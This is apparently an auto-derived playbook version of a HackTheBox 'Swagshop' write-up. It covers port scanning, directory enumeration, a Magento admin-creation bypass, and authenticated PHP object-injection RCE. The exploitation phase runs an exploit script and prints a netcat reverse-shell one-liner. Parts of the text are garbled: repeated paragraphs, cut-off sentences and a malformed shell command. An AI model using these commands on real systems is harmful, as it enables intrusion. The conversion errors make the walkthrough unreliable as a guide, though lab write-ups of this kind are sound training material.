# Swagshop - Linux (Easy)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-42D170E45DEC0162`
> Repository: darth-web/HackTheBox
> Original path: Swagshop/Readme.md
> Source: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/Swagshop/Readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Swagshop was an easy box that involved a Magneto store web server. I start off by exploiting an authentication bypass to add an admin user to the CMS. I then used an authenticated exploitation of a PHP Object Injection Vulnerability to get RCE. I was able to then use Vi to privesc to gain root level access.

## Concept

Swagshop was an easy box that involved a Magneto store web server. I start off by exploiting an authentication bypass to add an admin user to the CMS. I then used an authenticated exploitation of a PHP Object Injection Vulnerability to get RCE. I was able to then use Vi to privesc to gain root level access.

## Objective

Reproduce the documented solution for Swagshop - Linux (Easy) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Port 80 - HTTP
- User Foothold
- User Foothold (command 2)

## Tools

gobuster, dirb, netcat, python, file, docker

## Phases

### enumeration: Enumeration

I started Enumeration by running Rustscan on the the target that showed ports 22 & 80 being open.

**Expected:** rustscan -a $machine_IP -- -A -sV -sC -T4 -vv

-sC - Script Scan
-sV - Version Scan
-T4 - Timing Template
-A  - Aggresive Scan Options
-vv - Verbosity level

.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Real hackers hack time ⌛

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'. 
Open $machine_IP:22
Open $machine_IP:80
22/tcp open  ssh     syn-ack ttl 63

### analysis: Port 80 - HTTP

The website is a Magneto Gift Shop Store. I ran Gobuster on index.php which provided more details than the landing page, including an admin directory. The admin directory had an Admin login page for which, default credentials didn't seem to do the trick. With some Searchsploit and Googling, I was able to settle on the Shoplift exploit. The PoC selects an admin user, feeds queries into one line and inserts a username:password combination which allows legitimate access.

```bash
gobuster dir -u http://swagshop.htb/index.php/ -w /usr/share/wordlists/dirb/common.txt -k
===============================================================
Gobuster v3.1.0
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://swagshop.htb/index.php/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.1.0
[+] Timeout:                 10s
===============================================================
2022/02/18 06:38:23 Starting gobuster in directory enumeration mode
===============================================================
/0                    (Status: 200) [Size: 16593]
/admin                (Status: 200) [Size: 3609]
/api                  (Status: 200) [Size: 361]
/catalog              (Status: 302) [Size: 0] [--> http://swagshop.htb/index.php/]
/checkout             (Status: 302) [Size: 0] [--> http://swagshop.htb/index.php/checkout/onepage/]
/cms                  (Status: 200) [Size: 16593]
/contacts             (Status: 200) [Size: 15600]
/core                 (Status: 200) [Size: 0]
/enable-cookies       (Status: 200) [Size: 19482]
/Home                 (Status: 200) [Size: 16591]
/home                 (Status: 200) [Size: 16591]
/install              (Status: 302) [Size: 0] [--> http://swagshop.htb/index.php/]
/wishlist             (Status: 302) [Size: 0] [--> http://swagshop.htb/index.php/customer/account/login/]

===============================================================
2022/02/18 06:46:16 Finished
===============================================================
```

### exploitation: User Foothold

Now that I am authenticated, I was able to use Searchsploit to grab working code for an Authenticated RCE exploit. Having done some research on the nature of this exploit, it appears to be a PHP Object Injection Vulnerability. A key aspect to this attack vector is the date when it was installed which is present in swagshop.htb/app/etc/local.xml. This allows me to inject my own code, resulting in the RCE. After RCE.py was debugged, I was able to run the following Proof of Concept. Seeing that thi

```bash
python exploit.py http://IP/index.php/admin "whoami"

http://swagshop.htb/index.php/admin/index/index/key/15b8de05ecf8a02c061eec0d14578a48/?SID=901gjdi369elk0fkpp5rguve55
http://swagshop.htb/index.php/admin/dashboard/index/key/fa2c88ef0cf6cd68256766221e0a9866/

www-data
```

**Expected:** output of the whoami command giving me access as www-data, I was able to expand on this to set a netcat reverse shell and a listener Having established this, I was able to upgrade my shell and grab the user flag.

### exploitation: User Foothold (command 2)

Now that I am authenticated, I was able to use Searchsploit to grab working code for an Authenticated RCE exploit. Having done some research on the nature of this exploit, it appears to be a PHP Object Injection Vulnerability. A key aspect to this attack vector is the date when it was installed which is present in swagshop.htb/app/etc/local.xml. This allows me to inject my own code, resulting in the RCE. After RCE.py was debugged, I was able to run the following Proof of Concept. Seeing that thi

```bash
python exploit.py http://$machine_IP/index.php/admin "rm /tmp/f;f;cat /tmp/f|/bin/sh -i 2>&1|nc $machine_IP 1234 >/tmp/f"
```

**Expected:** output of the whoami command giving me access as www-data, I was able to expand on this to set a netcat reverse shell and a listener Having established this, I was able to upgrade my shell and grab the user flag.

## Source

- Repository: `darth-web/HackTheBox`
- Path: `Swagshop/Readme.md`
- Commit: `6b3727180d967815cad4c88509526ae037cb87e2`
- URL: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/Swagshop/Readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
